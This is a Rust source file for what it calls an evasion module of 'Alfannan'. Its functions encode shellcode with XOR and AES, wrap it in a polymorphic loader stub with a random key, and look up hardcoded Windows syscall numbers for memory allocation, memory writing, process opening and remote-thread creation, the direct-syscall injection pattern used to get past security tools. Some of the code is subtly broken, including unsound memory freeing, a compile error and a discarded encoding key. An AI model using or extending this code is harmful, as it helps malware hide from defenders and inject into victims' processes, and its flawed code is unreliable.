// Rust CGO evasion module for Alfannan
// Polymorphic shellcode + syscall stubs

use std::ffi::{CStr, CString};
use std::os::raw::c_char;

#[no_mangle]
pub extern "C" fn rust_xor_encrypt(data: *const u8, len: usize, key: *const u8, key_len: usize) -> *mut u8 {
    if data.is_null() || key.is_null() {
        return std::ptr::null_mut();
    }

    let data_slice = unsafe { std::slice::from_raw_parts(data, len) };
    let key_slice = unsafe { std::slice::from_raw_parts(key, key_len) };

    let mut result: Vec<u8> = data_slice.to_vec();
    for (i, byte) in result.iter_mut().enumerate() {
        *byte ^= key_slice[i % key_slice.len()];
    }

    let ptr = result.as_mut_ptr();
    std::mem::forget(result);
    ptr
}

#[no_mangle]
pub extern "C" fn rust_xor_decrypt(data: *const u8, len: usize, key: *const u8, key_len: usize) -> *mut u8 {
    rust_xor_encrypt(data, len, key, key_len)
}

#[no_mangle]
pub extern "C" fn rust_aes_encrypt(data: *const u8, len: usize, key: *const u8, key_len: usize) -> *mut u8 {
    if data.is_null() || key.is_null() || key_len < 16 {
        return std::ptr::null_mut();
    }

    let data_slice = unsafe { std::slice::from_raw_parts(data, len) };
    let key_slice = unsafe { std::slice::from_raw_parts(key, 32.min(key_len)) };

    use aes::cipher::{BlockEncrypt, KeyInit};
    use aes::Aes256;

    let cipher = Aes256::new_from_slice(key_slice).unwrap();
    let mut encrypted = data_slice.to_vec();

    for chunk in encrypted.chunks_mut(16) {
        if chunk.len() == 16 {
            let mut block = aes::Block::clone_from_slice(chunk);
            cipher.encrypt_block(&mut block);
            chunk.copy_from_slice(&block);
        }
    }

    let ptr = encrypted.as_mut_ptr();
    std::mem::forget(encrypted);
    ptr
}

#[no_mangle]
pub extern "C" fn rust_free_ptr(ptr: *mut u8) {
    if !ptr.is_null() {
        unsafe {
            let _ = Box::from_raw(ptr);
        }
    }
}

#[no_mangle]
pub extern "C" fn rust_syscall_stub(name: *const c_char) -> i32 {
    if name.is_null() {
        return -1;
    }

    let c_str = unsafe { CStr::from_ptr(name) };
    let name_str = match c_str.to_str() {
        Ok(s) => s,
        Err(_) => return -1,
    };

    match name_str {
        "NtAllocateVirtualMemory" => 0x0018,
        "NtProtectVirtualMemory" => 0x0050,
        "NtWriteVirtualMemory" => 0x003A,
        "NtCreateThreadEx" => 0x00C3,
        "NtOpenProcess" => 0x0026,
        "NtClose" => 0x000C,
        "NtReadVirtualMemory" => 0x003C,
        "NtQueryInformationProcess" => 0x0019,
        "NtCreateSection" => 0x004a,
        "NtMapViewOfSection" => 0x0028,
        _ => -1,
    }
}

#[no_mangle]
pub extern "C" fn rust_polymorphic_generate(shellcode: *const u8, len: usize) -> *mut u8 {
    if shellcode.is_null() || len == 0 {
        return std::ptr::null_mut();
    }

    let sc = unsafe { std::slice::from_raw_parts(shellcode, len) };

    // Generate random XOR key
    let key: [u8; 16] = rand::random();
    let mut encoded = sc.to_vec();

    for (i, byte) in encoded.iter_mut().enumerate() {
        *byte ^= key[i % 16];
    }

    // Build loader stub: [key(16)] + [encoded_shellcode]
    let mut result = Vec::with_capacity(16 + encoded.len());
    result.extend_from_slice(&key);
    result.extend_from_slice(&encoded);

    let ptr = result.as_mut_ptr();
    std::mem::forget(result);
    ptr
}

#[no_mangle]
pub extern "C" fn rust_polymorphic_len(shellcode: *const u8, len: usize) -> usize {
    if shellcode.is_null() {
        return 0;
    }
    16 + len
}

#[no_mangle]
pub extern "C" fn rust_shellcode_encode(data: *const u8, len: usize, method: *const c_char) -> *mut u8 {
    if data.is_null() || method.is_null() {
        return std::ptr::null_mut();
    }

    let method_str = unsafe {
        match CStr::from_ptr(method).to_str() {
            Ok(s) => s,
            Err(_) => return std::ptr::null_mut(),
        }
    };

    let data_slice = unsafe { std::slice::from_raw_parts(data, len) };

    let result: Vec<u8> = match method_str {
        "xor" => {
            let key: [u8; 1] = rand::random();
            data_slice.iter().map(|b| b ^ key[0]).collect()
        }
        "rol" => {
            data_slice.iter().map(|b| b.rotate_left(1)).collect()
        }
        "ror" => {
            data_slice.iter().map(|b| b.rotate_right(1)).collect()
        }
        "not" => {
            data_slice.iter().map(|b| !b).collect()
        }
        _ => data_slice.to_vec(),
    };

    let ptr = result.as_mut_ptr();
    std::mem::forget(result);
    ptr
}

#[no_mangle]
pub extern "C" fn rust_alloc_encrypted(size: usize) -> *mut u8 {
    if size == 0 {
        return std::ptr::null_mut();
    }

    let mut buf = Vec::with_capacity(size);
    buf.resize(size, 0);

    let ptr = buf.as_mut_ptr();
    std::mem::forget(buf);
    ptr
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_xor_encrypt_decrypt() {
        let data = b"Hello, Alfannan!";
        let key = b"key";

        let encrypted = rust_xor_encrypt(data.as_ptr(), data.len(), key.as_ptr(), key.len());
        assert!(!encrypted.is_null());

        let decrypted = rust_xor_decrypt(encrypted, data.len(), key.as_ptr(), key.len());
        assert!(!decrypted.is_null());

        let decrypted_slice = unsafe { std::slice::from_raw_parts(decrypted, data.len()) };
        assert_eq!(decrypted_slice, data);

        unsafe {
            let _ = Box::from_raw(encrypted);
            let _ = Box::from_raw(decrypted);
        }
    }

    #[test]
    fn test_syscall_stub() {
        assert_eq!(rust_syscall_stub(CString::new("NtAllocateVirtualMemory").unwrap().as_ptr()), 0x0018);
        assert_eq!(rust_syscall_stub(CString::new("NtCreateThreadEx").unwrap().as_ptr()), 0x00C3);
        assert_eq!(rust_syscall_stub(CString::new("NtOpenProcess").unwrap().as_ptr()), 0x0026);
        assert_eq!(rust_syscall_stub(CString::new("Invalid").unwrap().as_ptr()), -1);
    }

    #[test]
    fn test_polymorphic_generate() {
        let shellcode = b"\x90\x90\x90\x90\xCC\xCC";
        let result = rust_polymorphic_generate(shellcode.as_ptr(), shellcode.len());
        assert!(!result.is_null());

        let expected_len = 16 + shellcode.len();
        let result_slice = unsafe { std::slice::from_raw_parts(result, expected_len) };
        assert_eq!(result_slice.len(), expected_len);

        unsafe {
            let _ = Box::from_raw(result);
        }
    }

    #[test]
    fn test_shellcode_encode() {
        let data = b"\x90\x90\x90\x90";
        let method = CString::new("not").unwrap();
        let result = rust_shellcode_encode(data.as_ptr(), data.len(), method.as_ptr());
        assert!(!result.is_null());

        let result_slice = unsafe { std::slice::from_raw_parts(result, data.len()) };
        for b in result_slice {
            assert_eq!(*b, 0x6F); // NOT 0x90 = 0x6F
        }

        unsafe {
            let _ = Box::from_raw(result);
        }
    }
}
